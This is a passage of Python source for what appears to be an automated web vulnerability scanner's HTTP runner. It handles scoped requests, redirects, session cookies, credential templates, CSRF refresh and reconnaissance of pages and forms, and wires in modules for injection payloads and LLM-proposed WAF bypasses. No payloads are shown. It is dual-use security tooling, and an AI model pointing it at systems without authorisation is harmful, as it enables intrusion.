from __future__ import annotations

from contextvars import ContextVar, copy_context
from dataclasses import dataclass, field
from html.parser import HTMLParser
import copy
import hashlib
import importlib
import json
import os
import queue
import re
import secrets
import threading
import time
from typing import Any
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

import requests

from sage.core.csp_analyzer import analyze_csp
from sage.core.budget import HTTPRequestBudget, HTTPRequestBudgetExceeded, HTTPRequestLease
from sage.core.deterministic import endpoint_observations, extract_endpoints_from_text
from sage.core.diff_scorer import ResponseSnapshot, boolean_oracle, diff_signals, paired_boolean_oracle
from sage.core.oob_payloads import family_payload
from sage.core import probe_scorer
from sage.core import authz_scorer
from sage.core import nosqli_scorer
from sage.core import sql_payloads
from sage.core import ssti_scorer
from sage.core.response_evidence import canonical_body, json_diff_summary
from sage.core import waf_escalator
from sage.core import xss_chain
from sage.core.identity import ANONYMOUS, Identity
from sage.core.scope_guard import ScopeGuard
from sage.execution import signal_packs
from sage.execution.signal_packs import api_exposure, ctf_wargame, generic_web, http_hygiene


def _configured_max_response_bytes() -> int:
    try:
        configured = int(os.environ.get("SAGE_MAX_HTTP_RESPONSE_BYTES", "2000000"))
    except ValueError:
        configured = 2_000_000
    return max(16_384, configured)


class _ObservationHTMLParser(HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.links: list[str] = []
        self.scripts: list[str] = []
        self.forms: list[dict[str, Any]] = []
        self._title_parts: list[str] = []
        self._in_title = False
        self._current_form: dict[str, Any] | None = None

    @property
    def title(self) -> str:
        return "".join(self._title_parts).strip()

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        attr_map = {key.lower(): value or "" for key, value in attrs}
        tag = tag.lower()
        if tag == "title":
            self._in_title = True
            return
        if tag == "a" and attr_map.get("href"):
            self.links.append(attr_map["href"])
            return
        if tag == "script" and attr_map.get("src"):
            self.scripts.append(attr_map["src"])
            return
        if tag == "form":
            self._current_form = {
                "action": attr_map.get("action", ""),
                "method": (attr_map.get("method", "get") or "get").upper(),
                "fields": [],
            }
            return
        if tag in {"input", "textarea", "select"} and self._current_form is not None:
            name = attr_map.get("name", "").strip()
            if name:
                self._current_form["fields"].append(name)

    def handle_endtag(self, tag: str) -> None:
        tag = tag.lower()
        if tag == "title":
            self._in_title = False
            return
        if tag == "form" and self._current_form is not None:
            self.forms.append(self._current_form)
            self._current_form = None

    def handle_data(self, data: str) -> None:
        if self._in_title:
            self._title_parts.append(data)


@dataclass
class HTTPRunner:
    sessions: dict[str, requests.Session] = field(default_factory=dict)
    known_forms: dict[str, list[dict[str, Any]]] = field(default_factory=dict)
    scope_guard: ScopeGuard = field(default_factory=ScopeGuard)
    max_redirects: int = 10
    # Operator-provided identities for the access-control channel. Held here (never in steps
    # or evidence) so session tokens are not persisted. Empty => authz_probe is a no-op.
    identities: list[Identity] = field(default_factory=list)
    # Operator-imported raw/curl/HAR requests. The full templates can contain credentials,
    # so only opaque template ids are placed in planner steps and persisted runlogs.
    request_templates: dict[str, dict[str, Any]] = field(default_factory=dict, repr=False)
    session_headers: dict[str, dict[str, str]] = field(default_factory=dict, repr=False)
    # Optional LLM used only to *propose* WAF-bypass payload variants; the diff engine still
    # confirms, so it cannot add false positives. None => deterministic mutation fallback.
    llm: Any = None
    request_budget: HTTPRequestBudget | None = None
    tls_verify: bool | str = True
    request_count: int = 0
    response_bytes: int = 0
    _metrics_lock: threading.Lock = field(default_factory=threading.Lock, init=False, repr=False)
    _run_metrics: ContextVar[dict[str, int] | None] = field(
        default_factory=lambda: ContextVar("sage_http_run_metrics", default=None),
        init=False,
        repr=False,
    )
    max_response_bytes: int = field(
        default_factory=_configured_max_response_bytes
    )

    def _response_text(self, response: Any) -> str:
        limit = max(1, int(self.max_response_bytes))
        text = str(getattr(response, "text", "") or "")
        if bool(getattr(response, "_sage_response_truncated", False)):
            return text[:limit] + "\n[SAGE response truncated]"
        if len(text) <= limit:
            return text
        return text[:limit] + "\n[SAGE response truncated]"

    def _record_request(self, *, charge_budget: bool = True) -> None:
        if charge_budget and self.request_budget is not None:
            self.request_budget.acquire(channel="builtin_http")
        with self._metrics_lock:
            self.request_count += 1
            run_metrics = self._run_metrics.get()
            if run_metrics is not None:
                run_metrics["requests"] += 1

    def _open_request_lease(self) -> HTTPRequestLease | None:
        if self.request_budget is None:
            self._record_request(charge_budget=False)
            return None
        lease = self.request_budget.open_request(channel="builtin_http")
        self._record_request(charge_budget=False)
        return lease

    @staticmethod
    def _close_request_lease(lease: HTTPRequestLease | None) -> None:
        if lease is not None:
            lease.close()

    def _send_budgeted_request(
        self,
        session: requests.Session,
        *,
        method: str,
        url: str,
        params: dict[str, Any],
        data: Any,
        json_body: Any,
        headers: dict[str, Any],
        timeout: int,
    ) -> requests.Response:
        retryable = method.upper() in {"GET", "HEAD", "OPTIONS"}
        max_retries = self.request_budget.max_retries if self.request_budget is not None else 0
        attempt = 0
        while True:
            lease = self._open_request_lease()
            try:
                request_method = getattr(session, "request", None)
                kwargs = {
                    "url": url,
                    "params": params,
                    "data": data,
                    "json": json_body,
                    "headers": headers or None,
                    "timeout": timeout,
                    "allow_redirects": False,
                    "stream": True,
                }
                if callable(request_method):
                    response = request_method(method=method, **kwargs)
                else:
                    response = getattr(session, method.lower())(**kwargs)
                self._consume_bounded_response(response)
            except (requests.Timeout, requests.ConnectionError):
                self._close_request_lease(lease)
                if not retryable or attempt >= max_retries:
                    raise
                attempt += 1
                if self.request_budget is not None:
                    self.request_budget.record_retry()
                    self.request_budget.sleeper(self.request_budget.retry_delay(attempt))
                continue
            except Exception:
                self._close_request_lease(lease)
                raise
            self._close_request_lease(lease)
            if (
                retryable
                and response.status_code in {429, 502, 503, 504}
                and attempt < max_retries
            ):
                attempt += 1
                response.close()
                if self.request_budget is not None:
                    self.request_budget.record_retry()
                    retry_after = str(response.headers.get("Retry-After", "") or "").strip()
                    try:
                        delay = max(0.0, float(retry_after))
                    except ValueError:
                        delay = self.request_budget.retry_delay(attempt)
                    self.request_budget.sleeper(delay)
                continue
            return response

    def _record_response(self, response: Any, *, response_bytes: int | None = None) -> None:
        if response_bytes is None:
            try:
                state = vars(response)
                content = state.get("_content", state.get("content"))
                if isinstance(content, (bytes, bytearray)):
                    response_bytes = len(content)
                elif bool(getattr(response, "_content_consumed", True)):
                    response_bytes = len(str(getattr(response, "text", "") or "").encode("utf-8"))
                else:
                    # Accessing ``content`` or ``text`` on a streaming response consumes it.
                    response_bytes = 0
            except Exception:
                response_bytes = 0
        with self._metrics_lock:
            self.response_bytes += response_bytes
            run_metrics = self._run_metrics.get()
            if run_metrics is not None:
                run_metrics["response_bytes"] += response_bytes

    def _consume_bounded_response(self, response: Any) -> None:
        iter_content = getattr(response, "iter_content", None)
        if not callable(iter_content):
            self._record_response(response)
            return

        body = bytearray()
        limit = max(1, int(self.max_response_bytes))
        read_limit = limit + 1
        try:
            for chunk in iter_content(chunk_size=min(65_536, read_limit)):
                if not chunk:
                    continue
                if isinstance(chunk, str):
                    chunk = chunk.encode("utf-8", errors="replace")
                remaining = read_limit - len(body)
                if remaining <= 0:
                    break
                body.extend(chunk[:remaining])
                if len(body) >= read_limit:
                    break
        finally:
            close = getattr(response, "close", None)
            if callable(close):
                close()

        truncated = len(body) > limit
        content = bytes(body[:limit])
        response._content = content
        response._content_consumed = True
        response._sage_response_truncated = truncated
        self._record_response(response, response_bytes=len(body))

    def metrics_snapshot(self) -> tuple[int, int]:
        with self._metrics_lock:
            return self.request_count, self.response_bytes

    @staticmethod
    def _session_key(target: str) -> str:
        parsed = urlparse(target if "://" in target else f"http://{target}")
        scheme = parsed.scheme or "http"
        netloc = parsed.netloc or parsed.path
        return f"{scheme}://{netloc}"

    def _session(self, target: str) -> requests.Session:
        key = self._session_key(target)
        if key not in self.sessions:
            self.sessions[key] = requests.Session()
        self.sessions[key].verify = self.tls_verify
        return self.sessions[key]

    @staticmethod
    def _cookie_matches_host(host: str, domain: str) -> bool:
        normalized = str(domain or "").strip().lstrip(".").lower()
        host = str(host or "").strip().lower()
        return bool(normalized and host and (host == normalized or host.endswith("." + normalized)))

    def configure_browser_session(
        self,
        *,
        target: str,
        cookies: list[dict[str, Any]],
        headers: dict[str, str] | None = None,
        authenticated_origin: str = "",
    ) -> None:
        """Apply a captured browser session to the target origin without persisting it."""
        parsed = urlparse(target if "://" in target else f"https://{target}")
        if parsed.scheme not in {"http", "https"} or not parsed.hostname:
            raise ValueError("browser session target must be an HTTP(S) URL")
        origins = list(dict.fromkeys([target, authenticated_origin or target]))
        for origin in origins:
            session = self._session(origin)
            for raw in cookies or []:
                if not isinstance(raw, dict) or not raw.get("name"):
                    continue
                domain = str(raw.get("domain", "") or parsed.hostname)
                if not self._cookie_matches_host(parsed.hostname, domain):
                    continue
                expires_raw = raw.get("expires")
                try:
                    expires = int(float(expires_raw)) if expires_raw not in {None, "", -1} else None
                except (TypeError, ValueError):
                    expires = None
                cookie = requests.cookies.create_cookie(
                    name=str(raw["name"]),
                    value=str(raw.get("value", "") or ""),
                    domain=domain,
                    path=str(raw.get("path", "/") or "/"),
                    secure=bool(raw.get("secure", False)),
                    expires=expires,
                    rest={"HttpOnly": bool(raw.get("httpOnly", False))},
                )
                session.cookies.set_cookie(cookie)
        allowed_headers = {
            str(key): str(value)
            for key, value in (headers or {}).items()
            if str(key).lower() in {"authorization"}
        }
        if allowed_headers:
            self.session_headers[self._session_key(authenticated_origin or target)] = allowed_headers

    def clear_sensitive_state(self) -> None:
        self.identities = []
        self.request_templates.clear()
        self.session_headers.clear()
        for session in self.sessions.values():
            session.cookies.clear()
            session.close()
        self.sessions.clear()

    @staticmethod
    def _build_url(target: str, request_cfg: dict[str, Any]) -> str:
        if request_cfg.get("url"):
            return str(request_cfg["url"])
        path = str(request_cfg.get("path", "") or "")
        if not path:
            return target
        if path.startswith("http://") or path.startswith("https://"):
            return path
        return urljoin(target.rstrip("/") + "/", path.lstrip("/"))

    @staticmethod
    def _without_query_fields(url: str, fields: set[str]) -> str:
        """Remove fields that a probe will supply, retaining every companion query value."""
        if not fields:
            return url
        parsed = urlparse(url)
        retained = [
            (key, value)
            for key, value in parse_qsl(parsed.query, keep_blank_values=True)
            if key not in fields
        ]
        return urlunparse(parsed._replace(query=urlencode(retained, doseq=True)))

    @staticmethod
    def _scope_allowlist(step: dict) -> list[str]:
        raw = step.get("scope_allowlist", [])
        if isinstance(raw, str):
            return [raw] if raw.strip() else []
        if isinstance(raw, list):
            return [str(item).strip() for item in raw if str(item).strip()]
        return []

    @staticmethod
    def _scope_denied_result(url: str, *, detail: str = "request") -> dict:
        return {
            "observations": [],
            "stdout": "",
            "stderr": f"{detail} out of scope: {url}",
            "exit_code": 403,
            "runner": "builtin",
        }

    def _scope_denial(self, url: str, allowlist: list[str], *, detail: str = "request") -> dict | None:
        if not allowlist or self.scope_guard.allow_resolved(target=url, allowlist=allowlist):
            return None
        return self._scope_denied_result(url, detail=detail)

    def _request_with_scope(
        self,
        session: requests.Session,
        *,
        method: str,
        url: str,
        params: dict[str, Any],
        data: Any,
        json_body: Any,
        headers: dict[str, Any],
        timeout: int,
        allow_redirects: bool,
        allowlist: list[str],
    ) -> tuple[requests.Response | None, dict | None]:
        denial = self._scope_denial(url, allowlist)
        if denial is not None:
            return None, denial

        current_url = url
        current_method = method
        current_params = params
        current_data = data
        current_json = json_body
        initial_origin = self._session_key(url)
        for redirect_count in range(self.max_redirects + 1):
            request_headers = dict(headers)
            current_origin = self._session_key(current_url)
            if current_origin != initial_origin:
                request_headers = {
                    key: value
                    for key, value in request_headers.items()
                    if str(key).lower() not in {"authorization", "proxy-authorization", "cookie"}
                }
            request_headers = {
                **self.session_headers.get(current_origin, {}),
                **request_headers,
            }
            response = self._send_budgeted_request(
                session,
                method=current_method,
                url=current_url,
                params=current_params,
                data=current_data,
                json_body=current_json,
                headers=request_headers,
                timeout=timeout,
            )
            if not allow_redirects:
                return response, None
            if response.status_code not in {301, 302, 303, 307, 308}:
                return response, None
            location = response.headers.get("Location")
            if not location:
                return response, None
            next_url = urljoin(response.url or current_url, location)
            denial = self._scope_denial(next_url, allowlist, detail="redirect")
            if denial is not None:
                denial["stdout"] = f"Blocked redirect: {response.url or current_url} -> {next_url}"
                return None, denial
            if redirect_count >= self.max_redirects:
                return None, {
                    "observations": [],
                    "stdout": "",
                    "stderr": f"too many redirects after {self.max_redirects}",
                    "exit_code": 1,
                    "runner": "builtin",
                }
            if response.status_code == 303 or (
                response.status_code in {301, 302} and current_method not in {"GET", "HEAD"}
            ):
                current_method = "GET"
                current_params = {}
                current_data = None
                current_json = None
            current_url = next_url
        return None, {
            "observations": [],
            "stdout": "",
            "stderr": f"too many redirects after {self.max_redirects}",
            "exit_code": 1,
            "runner": "builtin",
        }

    @staticmethod
    def _normalize_mapping(value: Any) -> dict[str, Any]:
        return value if isinstance(value, dict) else {}

    @staticmethod
    def _normalize_body(value: Any) -> Any:
        if isinstance(value, (dict, list, tuple, str, bytes)):
            return value
        return None

    def configure_request_template(self, template: dict[str, Any]) -> str:
        """Register a credential-bearing request template in memory and return its opaque id."""
        template_id = str(template.get("template_id", "") or "").strip()
        url = str(template.get("url", "") or "").strip()
        parsed = urlparse(url)
        if not template_id or parsed.scheme not in {"http", "https"} or not parsed.hostname:
            raise ValueError("invalid imported request template")
        stored = copy.deepcopy(template)
        stored["method"] = str(stored.get("method", "GET") or "GET").upper()
        stored["headers"] = {
            str(key): str(value)
            for key, value in self._normalize_mapping(stored.get("headers")).items()
            if str(key).lower() not in {"host", "content-length", "connection", "proxy-connection"}
        }
        self.request_templates[template_id] = stored
        return template_id

    @staticmethod
    def _mapping_key(mapping: dict[str, Any], wanted: str) -> str:
        return next((key for key in mapping if str(key).lower() == wanted.lower()), wanted)

    @staticmethod
    def _set_json_path(root: Any, path: list[Any], value: Any) -> None:
        current = root
        for segment in path[:-1]:
            if isinstance(current, dict):
                current = current[segment]
            elif isinstance(current, list) and isinstance(segment, int):
                current = current[segment]
            else:
                raise KeyError(path)
        final = path[-1]
        if isinstance(current, dict):
            current[final] = value
        elif isinstance(current, list) and isinstance(final, int):
            current[final] = value
        else:
            raise KeyError(path)

    @staticmethod
    def _json_path_value(root: Any, path: list[Any]) -> Any:
        current = root
        for segment in path:
            if isinstance(current, dict):
                current = current[segment]
            elif isinstance(current, list) and isinstance(segment, int):
                current = current[segment]
            else:
                raise KeyError(path)
        return current

    @staticmethod
    def _replace_path_segment(url: str, index: int, value: str) -> str:
        parsed = urlparse(url)
        segments = parsed.path.split("/")
        populated = [position for position, segment in enumerate(segments) if segment]
        if index < 0 or index >= len(populated):
            raise KeyError(index)
        segments[populated[index]] = value
        return urlunparse(parsed._replace(path="/".join(segments)))

    def _template_baseline(self, template_id: str, location: str, path: list[Any]) -> str:
        template = self.request_templates.get(template_id)
        if template is None:
            raise KeyError(template_id)
        name = str(path[-1]) if path else ""
        if location == "query":
            query = urlparse(str(template["url"])).query
            return next((value for key, value in parse_qsl(query, keep_blank_values=True) if key == name), "")
        if location == "data" and isinstance(template.get("body"), list):
            return next((str(value) for key, value in template["body"] if str(key) == name), "")
        if location == "json":
            return str(self._json_path_value(template.get("body"), path))
        if location == "header":
            headers = self._normalize_mapping(template.get("headers"))
            return str(headers.get(self._mapping_key(headers, name), ""))
        if location == "path" and path:
            segments = [segment for segment in urlparse(str(template["url"])).path.split("/") if segment]
            return str(segments[int(path[0])])
        return ""

    def _materialize_request_template(
        self,
        template_id: str,
        *,
        location: str = "",
        path: list[Any] | None = None,
        value: str | None = None,
    ) -> dict[str, Any]:
        template = copy.deepcopy(self.request_templates.get(template_id))
        if template is None:
            raise KeyError(template_id)
        method = str(template.get("method", "GET") or "GET").upper()
        url = str(template.get("url", ""))
        headers = self._normalize_mapping(template.get("headers"))
        body_kind = str(template.get("body_kind", "none"))
        body = template.get("body")
        params: dict[str, Any] = {}
        data: Any = None
        json_body: Any = None
        if body_kind == "json":
            json_body = body
        elif body_kind == "form":
            data = body
        elif body_kind in {"raw", "multipart"}:
            data = body
        mutation_path = list(path or [])
        if location and value is not None:
            name = str(mutation_path[-1]) if mutation_path else ""
            if location == "query":
                parsed = urlparse(url)
                query = [(key, item) for key, item in parse_qsl(parsed.query, keep_blank_values=True) if key != name]
                query.append((name, value))
                url = urlunparse(parsed._replace(query=urlencode(query, doseq=True)))
            elif location == "data" and isinstance(data, list):
                data = [(key, value if str(key) == name else item) for key, item in data]
            elif location == "json" and mutation_path:
                self._set_json_path(json_body, mutation_path, value)
            elif location == "header":
                key = self._mapping_key(headers, name)
                headers[key] = value
            elif location == "path" and mutation_path:
                url = self._replace_path_segment(url, int(mutation_path[0]), value)
        return {
            "method": method,
            "url": url,
            "params": params,
            "data": data,
            "json": json_body,
            "headers": headers,
        }

    @staticmethod
    def _csrf_token(html: str, field: str) -> str:
        escaped = re.escape(field)
        for pattern in (
            rf"name=[\"']{escaped}[\"'][^>]*value=[\"']([^\"']*)[\"']",
            rf"value=[\"']([^\"']*)[\"'][^>]*name=[\"']{escaped}[\"']",
        ):
            match = re.search(pattern, html or "", flags=re.IGNORECASE)
            if match:
                return match.group(1)
        return ""

    @staticmethod
    def _replace_named_value(value: Any, field: str, token: str) -> bool:
        if isinstance(value, dict):
            for key, item in value.items():
                if str(key) == field:
                    value[key] = token
                    return True
                if HTTPRunner._replace_named_value(item, field, token):
                    return True
        elif isinstance(value, list):
            for index, item in enumerate(value):
                if isinstance(item, tuple) and len(item) == 2 and str(item[0]) == field:
                    value[index] = (item[0], token)
                    return True
                if HTTPRunner._replace_named_value(item, field, token):
                    return True
        return False

    def _refresh_template_csrf(
        self,
        template_id: str,
        *,
        session: requests.Session,
        timeout: int,
        allowlist: list[str],
    ) -> dict | None:
        template = self.request_templates.get(template_id)
        csrf = self._normalize_mapping(template.get("csrf")) if template else {}
        if not csrf:
            return None
        source_url = str(csrf.get("url", "") or "")
        field = str(csrf.get("field", "") or "")
        header = str(csrf.get("header", "") or "")
        if not source_url or not (field or header):
            return {"observations": [], "stdout": "", "stderr": "invalid CSRF refresh configuration", "exit_code": 2, "runner": "builtin"}
        response, denial = self._request_with_scope(
            session,
            method="GET",
            url=source_url,
            params={},
            data=None,
            json_body=None,
            headers={},
            timeout=timeout,
            allow_redirects=True,
            allowlist=allowlist,
        )
        if denial is not None:
            return denial
        token_name = field or header
        token = self._csrf_token(self._response_text(response), token_name) if response is not None else ""
        if not token:
            return {"observations": [], "stdout": "", "stderr": f"CSRF token not found: {token_name}", "exit_code": 2, "runner": "builtin"}
        assert template is not None
        if field and not self._replace_named_value(template.get("body"), field, token):
            return {"observations": [], "stdout": "", "stderr": f"CSRF request field not found: {field}", "exit_code": 2, "runner": "builtin"}
        if header:
            headers = self._normalize_mapping(template.get("headers"))
            headers[self._mapping_key(headers, header)] = token
            template["headers"] = headers
        return None

    def ingest_cached_observations(self, observations: list[dict[str, Any]]) -> None:
        for item in observations:
            if str(item.get("type", "")) != "form":
                continue
            raw = item.get("value", "")
            try:
                form = json.loads(str(raw))
            except Exception:
                continue
            if not isinstance(form, dict):
                continue
            source_url = str(form.get("source_url", "") or "")
            if not source_url:
                continue
            existing = self.known_forms.setdefault(source_url, [])
            if form not in existing:
                existing.append(form)

    @staticmethod
    def _cookie_flags(response: requests.Response) -> list[dict[str, Any]]:
        """Extract per-cookie security flags (httponly/secure/samesite) set by this response."""
        flags: list[dict[str, Any]] = []
        for cookie in getattr(response, "cookies", None) or []:
            httponly = cookie.has_nonstandard_attr("HttpOnly") or cookie.has_nonstandard_attr("httponly")
            samesite = cookie.get_nonstandard_attr("SameSite") or cookie.get_nonstandard_attr("samesite") or ""
            flags.append(
                {
                    "name": cookie.name,
                    "secure": bool(cookie.secure),
                    "httponly": bool(httponly),
                    "samesite": samesite,
                }
            )
        return flags

    def _extract_observations(
        self,
        target: str,
        request_cfg: dict[str, Any],
        response: requests.Response,
        packs: list[str] | None = None,
    ) -> list[dict[str, Any]]:
        active_packs = set(packs) if packs else set(signal_packs.ALL_PACKS)
        observations: list[dict[str, Any]] = []
        response_url = response.url
        observations.append({"type": "endpoint", "value": response_url, "confidence": 0.95})
        observations.append({"type": "http_status", "value": str(response.status_code), "confidence": 0.95})

        content_type = response.headers.get("Content-Type", "")
        if content_type:
            observations.append({"type": "service", "value": content_type, "confidence": 0.7})
            lowered_content_type = content_type.lower()
            if "json" in lowered_content_type:
                observations.append({"type": "api_finding", "value": "json_response", "confidence": 0.75})
            if "graphql" in lowered_content_type:
                observations.append({"type": "api_finding", "value": "graphql_content_type", "confidence": 0.8})

        csp = response.headers.get("Content-Security-Policy", "")
        if csp:
            csp_analysis = analyze_csp(csp)
            if not csp_analysis["bypassable"]:
                observations.append(
                    {"type": "security_control", "value": "csp_strong", "confidence": 0.9}
                )

        for header_name in ("Server", "X-Powered-By", "WWW-Authenticate"):
            header_value = response.headers.get(header_name)
            if header_value:
                observations.append(
                    {
                        "type": "service",
                        "value": f"{header_name.lower()}:{header_value}",
                        "confidence": 0.72,
                    }
                )

        parsed = urlparse(response_url)
        for key, _ in parse_qsl(parsed.query, keep_blank_values=True):
            observations.append({"type": "parameter", "value": key, "confidence": 0.8})

        body = self._response_text(response)
        parser = _ObservationHTMLParser()
        try:
            parser.feed(body)
        except Exception:
            pass

        if parser.title:
            observations.append({"type": "service", "value": f"title:{parser.title}", "confidence": 0.7})

        for link in parser.links[:50]:
            absolute = urljoin(response_url, link)
            observations.append({"type": "endpoint", "value": absolute, "confidence": 0.75})
            lowered_link = absolute.lower()
            if "graphql" in lowered_link:
                observations.append({"type": "api_finding", "value": "graphql_endpoint", "confidence": 0.82})
            if any(token in lowered_link for token in ("login", "signin", "auth")):
                observations.append({"type": "auth_surface", "value": absolute, "confidence": 0.8})

        for script_src in parser.scripts[:20]:
            absolute = urljoin(response_url, script_src)
            observations.append({"type": "endpoint", "value": absolute, "confidence": 0.65})

        for redirect_path in self._extract_js_redirects(body)[:10]:
            observations.append({"type": "endpoint", "value": urljoin(response_url, redirect_path), "confidence": 0.7})

        extracted_urls = []
        for js_url in self._extract_js_urls(body)[:20]:
            extracted_urls.append(urljoin(response_url, js_url))
        extracted_urls.extend(extract_endpoints_from_text(body, response_url, limit=80))
        seen_extracted: set[str] = set()
        for absolute in extracted_urls:
            if absolute in seen_extracted:
                continue
            seen_extracted.add(absolute)
            observations.append({"type": "endpoint", "value": absolute, "confidence": 0.74})
            observations.extend(endpoint_observations(absolute))

        for form in parser.forms[:20]:
            action = urljoin(response_url, str(form.get("action", "") or ""))
            method = str(form.get("method", "GET")).upper()
            fields = [field for field in form.get("fields", []) if isinstance(field, str)]
            stored_form = {"action": action, "method": method, "fields": fields, "source_url": response_url}
            self.known_forms.setdefault(response_url, []).append(stored_form)
            observations.append(
                {
                    "type": "form",
                    "value": json.dumps(stored_form, ensure_ascii=True),
                    "confidence": 0.85,
                }
            )
            if any(field.lower() in {"username", "password", "email"} for field in fields):
                observations.append({"type": "auth_surface", "value": action or response_url, "confidence": 0.82})
            for field in fields:
                observations.append({"type": "parameter", "value": field, "confidence": 0.8})

        request_values: list[str] = []
        for mapping_key in ("params", "data", "json"):
            mapping = self._normalize_mapping(request_cfg.get(mapping_key))
            for value in mapping.values():
                if isinstance(value, (str, int, float)) and str(value):
                    request_values.append(str(value))

        for value in request_values[:20]:
            if value and value in body:
                observations.append({"type": "reflection", "value": value, "confidence": 0.85})

        lowered_body = body.lower()
        if "generic_web" in active_packs:
            observations.extend(generic_web.marker_execution_hints(request_values, body))
        if "__schema" in lowered_body or '"query"' in lowered_body and "graphql" in lowered_body:
            observations.append({"type": "api_finding", "value": "graphql_response_hint", "confidence": 0.76})
        if any(token in lowered_body for token in ("csrf", "csrf_token", "_token")):
            observations.append({"type": "security_control", "value": "csrf_token_present", "confidence": 0.72})
        if response.status_code in {401, 403}:
            observations.append({"type": "auth_signal", "value": str(response.status_code), "confidence": 0.78})
        if response.status_code >= 500:
            observations.append({"type": "vuln", "value": "server_error_from_input", "confidence": 0.78})

        if "ctf_wargame" in active_packs:
            observations.extend(ctf_wargame.impact_hints(body))
        if "generic_web" in active_packs:
            observations.extend(generic_web.impact_hints(body, content_type=content_type))
        if "api_exposure" in active_packs:
            observations.extend(api_exposure.json_exposure_hints(response_url, content_type, body))
        if "http_hygiene" in active_packs:
            is_html = "html" in (content_type or "").lower()
            is_https = urlparse(response_url).scheme == "https"
            observations.extend(
                http_hygiene.header_hints(
                    dict(response.headers), is_html=is_html, is_https=is_https, status=response.status_code
                )
            )
            observations.extend(http_hygiene.cookie_hints(self._cookie_flags(response), is_https=is_https))
            observations.extend(http_hygiene.secret_leak_hints(body))
            observations.extend(http_hygiene.exposed_content_hints(response_url, body, content_type))

        deduped: list[dict[str, Any]] = []
        seen: set[tuple[str, str]] = set()
        for item in observations:
            key = (str(item.get("type", "")), str(item.get("value", "")))
            if key in seen:
                continue
            seen.add(key)
            deduped.append(item)
        return deduped

    @staticmethod
    def _extract_js_redirects(body: str) -> list[str]:
        redirects: list[str] = []
        for pattern in (
            r"window\.location\.href\s*=\s*['\"]([^'\"]+)['\"]",
            r"location\.href\s*=\s*['\"]([^'\"]+)['\"]",
            r"window\.location\s*=\s*['\"]([^'\"]+)['\"]",
        ):
            for match in re.finditer(pattern, body or "", flags=re.IGNORECASE):
                value = match.group(1).strip()
                if value:
                    redirects.append(value)
        return redirects

    @staticmethod
    def _extract_js_urls(body: str) -> list[str]:
        urls: list[str] = []
        for pattern in (
            r"\bfetch\(\s*['\"]([^'\"]+)['\"]",
            r"\baxios\.(?:get|post|put|delete)\(\s*['\"]([^'\"]+)['\"]",
            r"\$\.ajax\(\s*\{[^}]*\burl\s*:\s*['\"]([^'\"]+)['\"]",
            r"\$\.get(?:JSON)?\(\s*['\"]([^'\"]+)['\"]",
            r"\$\.post\(\s*['\"]([^'\"]+)['\"]",
        ):
            for match in re.finditer(pattern, body or "", flags=re.IGNORECASE | re.DOTALL):
                value = match.group(1).strip()
                if value and not value.lower().startswith(("javascript:", "data:")) and value not in urls:
                    urls.append(value)
        return urls

    def _http_like_output(self, response: requests.Response, body_override: str | None = None) -> str:
        status_line = f"HTTP/1.1 {response.status_code} {getattr(response, 'reason', '') or ''}".rstrip()
        header_lines = [status_line]
        for key, value in response.headers.items():
            header_lines.append(f"{key}: {value}")
        body = self._response_text(response) if body_override is None else body_override[: self.max_response_bytes]
        return "\r\n".join(header_lines) + "\r\n\r\n" + (body or "")

    @staticmethod
    def _dedupe_observations(observations: list[dict[str, Any]]) -> list[dict[str, Any]]:
        deduped: list[dict[str, Any]] = []
        seen: set[tuple[str, str]] = set()
        for item in observations:
            key = (str(item.get("type", "")), str(item.get("value", "")))
            if key in seen:
                continue
            seen.add(key)
            deduped.append(item)
        return deduped

    @staticmethod
    def _load_mcp_parser():
        module = importlib.import_module("sage.parsers.api.mcp")
        return getattr(module, "parse")

    @staticmethod
    def _extract_sse_endpoint(response: requests.Response) -> tuple[str, str]:
        body_lines: list[str] = []
        current_event = ""
        endpoint = ""
        for raw_line in response.iter_lines(decode_unicode=True):
            if raw_line is None:
                continue
            line = raw_line.rstrip("\r")
            body_lines.append(line)
            stripped = line.strip()
            if stripped.startswith("event:"):
                current_event = stripped[6:].strip()
            elif stripped.startswith("data:"):
                data = stripped[5:].strip()
                if current_event == "endpoint" and data:
                    endpoint = data
                    break
        return endpoint, "\n".join(body_lines)

    def _open_mcp_sse_transport(self, target: str, timeout: int) -> tuple[str, requests.Response | None, dict[str, Any] | None]:
        endpoint_queue: queue.Queue[str | None] = queue.Queue(maxsize=1)
        ready = threading.Event()
        stop = threading.Event()
        message_ready = threading.Event()
        lock = threading.Lock()
        holder: dict[str, Any] = {"response": None, "body": "", "error": None}

        def _worker() -> None:
            lease: HTTPRequestLease | None = None
            try:
                lease = self._open_request_lease()
                response = requests.get(
                    target,
                    headers={"Accept": "text/event-stream"},
                    stream=True,
                    timeout=(min(timeout, 5), timeout),
                    allow_redirects=False,
                )
                holder["response"] = response
                content_type = str(response.headers.get("Content-Type", "")).lower()
                if not response.ok or "text/event-stream" not in content_type:
                    self._consume_bounded_response(response)
                    holder["body"] = self._response_text(response)
                    endpoint_queue.put(None)
                    ready.set()
                    return
                self._record_response(response, response_bytes=0)
                body_lines: list[str] = []
                body_bytes = 0
                stored_body_bytes = 0
                body_truncated = False
                current_event = ""
                endpoint = ""
                for raw_line in response.iter_lines(decode_unicode=True):
                    if raw_line is None:
                        continue
                    line = raw_line.rstrip("\r")
                    encoded_size = len((line + "\n").encode("utf-8", errors="replace"))
                    body_bytes = min(self.max_response_bytes + 1, body_bytes + encoded_size)
                    if not body_truncated:
                        if stored_body_bytes + encoded_size <= self.max_response_bytes:
                            body_lines.append(line)
                            stored_body_bytes += encoded_size
                        else:
                            body_lines.append("[SAGE response truncated]")
                            body_truncated = True
                    stripped = line.strip()
                    if stripped.startswith("event:"):
                        current_event = stripped[6:].strip()
                    elif stripped.startswith("data:"):
                        data = stripped[5:].strip()
                        if current_event == "endpoint" and data and not endpoint:
                            endpoint = data
                            endpoint_queue.put(endpoint)
                            ready.set()
                        if data.startswith("{") and '"jsonrpc"' in data:
                            with lock:
                                holder["body"] = "\n".join(body_lines)
                            message_ready.set()
                    if stop.is_set():
                        break
                with lock:
                    holder["body"] = "\n".join(body_lines)
                self._record_response(response, response_bytes=body_bytes)
                if not ready.is_set():
                    endpoint_queue.put(endpoint or None)
                    ready.set()
            except Exception as exc:
                holder["error"] = exc
                if not ready.is_set():
                    endpoint_queue.put(None)
                    ready.set()
            finally:
                stop.wait(2)
                response = holder.get("response")
                if response is not None:
                    try:
                        response.close()
                    except Exception:
                        pass
                self._close_request_lease(lease)

        worker_context = copy_context()
